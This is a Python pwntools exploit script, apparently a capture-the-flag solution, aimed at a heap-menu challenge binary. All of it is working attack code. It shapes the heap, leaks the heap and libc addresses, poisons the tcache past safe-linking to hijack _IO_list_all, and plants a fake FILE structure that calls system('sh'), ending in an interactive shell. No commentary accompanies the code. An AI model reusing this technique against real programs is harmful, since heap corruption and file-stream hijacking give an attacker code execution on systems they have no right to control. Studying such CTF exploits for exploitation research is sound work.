#!/usr/bin/env python3

from pwn import *

context.terminal = ["foot", "-e", "sh", "-c"]

exe = ELF('prob_patched', checksec=False)
libc = ELF('libc.so.6', checksec=False)
context.binary = exe

info = log.info

s    = lambda data, proc=None, **kw: (proc or p).send(data, **kw)
sa   = lambda delim, data=b"", proc=None, **kw: (proc or p).sendafter(delim, data, **kw)
sl   = lambda data=b"", proc=None, **kw: (proc or p).sendline(data, **kw)
sla  = lambda delim, data=b"", proc=None, **kw: (proc or p).sendlineafter(delim, data, **kw)
sn   = lambda num, proc=None, **kw: (proc or p).send(str(num).encode(), **kw)
sna  = lambda delim, num, proc=None, **kw: (proc or p).sendafter(delim, str(num).encode(), **kw)
sln  = lambda num, proc=None, **kw: (proc or p).sendline(str(num).encode(), **kw)
slna = lambda delim, num, proc=None, **kw: (proc or p).sendlineafter(delim, str(num).encode(), **kw)
ru   = lambda delim, proc=None, **kw: (proc or p).recvuntil(delim, **kw)
rl   = lambda proc=None, **kw: (proc or p).recvline(**kw)
r    = lambda numb=4096, proc=None, **kw: (proc or p).recv(numb, **kw)


def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''

        b*0x15555528ec52
        c
        ''')
        sleep(1)


if args.REMOTE:
    p = remote('0', 5000)
else:
    p = process([exe.path])
GDB()

def mkdir(idx, name):
    sla(b'$ ', b'3')
    slna(b'slot: ', idx)
    sla(b'name: ', name)

def cd(idx):
    sla(b'$ ', b'4')
    slna(b'slot: ', idx)

def write_file(idx, data):
    sla(b'$ ', b'1')
    slna(b'file idx: ', idx)
    slna(b'size: ', len(data))
    s(data)

def read_file(idx):
    sla(b'$ ', b'2')
    slna(b'file idx: ', idx)

mkdir(0, b'ahihi')
cd(0)

write_file(0, b"0" * 0x78)
write_file(1, p64(0xA1) + b"G" * (0x20 - 8))
for index in range(2, 9):
    write_file(index, b'\0' * 0x78)

big = bytearray(b"9" * 0x1200)
big[0x20:0x28] = p64(0x21)
write_file(9, bytes(big))
write_file(10, b"10" * 0x20)

for index in range(2, 9):
    read_file(index)
read_file(9)
read_file(0)

mkdir(1, b"j"*0xf)
read_file(0)
ru(b'data    : ')
r(0xc8)

heap_base = u64(r(8)) << 12
info(f"heap_base = {heap_base:#x}")

r(0x458)
libc_leak = u64(r(6).ljust(8, b"\x00")) 
libc.address = libc_leak-0x21a300
info(f"libc_leak = {libc_leak:#x}")
info(f'libc_base = {libc.address:#x}')

io = FileStructure()
io.flags = 0x3b01010101010101
io._IO_read_ptr = b'sh'

# io._IO_write_base = heap_base+0x8c8-0x68
# io._IO_write_ptr = libc.sym.system
io._IO_write_base = 0
io._IO_write_ptr = libc.sym.system
io.chain = libc.sym._IO_2_1_stdout_
io.vtable = libc.sym._IO_wfile_jumps
io._lock = heap_base
io._wide_data = heap_base+0xa70-0xe0# check later

io = bytes(io).ljust(0x1d0, b'\0') + p64(heap_base+0x8c8-0x68)

write_file(11, b'\0'*8 + bytes(io).ljust(0x200, b'\0'))

for index in range(2, 9):
    write_file(index, b'\0' * 0x78)

load = flat(
    0xA1, heap_base+0x360, 
    0, 0,
    0xA1, heap_base+0x380,
    0, 0,
).ljust(0x78, b'\x00')


write_file(12, load)
cd(1)

write_file(9, b"L" * 0x78)
read_file(9)

read_file(6)

read_file(2)

fake_sl = ((heap_base+0x380) >> 12 ) ^ libc.sym._IO_list_all-0x20

load = flat(
    0xa1,
    fake_sl, 0, 
    0, 0,
    0, 0,
    0, 0,
    0, 0,
    0xa0, 0x41
).ljust(0x78, b'h')

write_file(10, load)
write_file(10, b'h'*0x78)

load = flat(
    0, heap_base+0x8a0,
    
).ljust(0x78, b'\0')

write_file(10, load)

sl(b'hihi')
 
p.interactive()
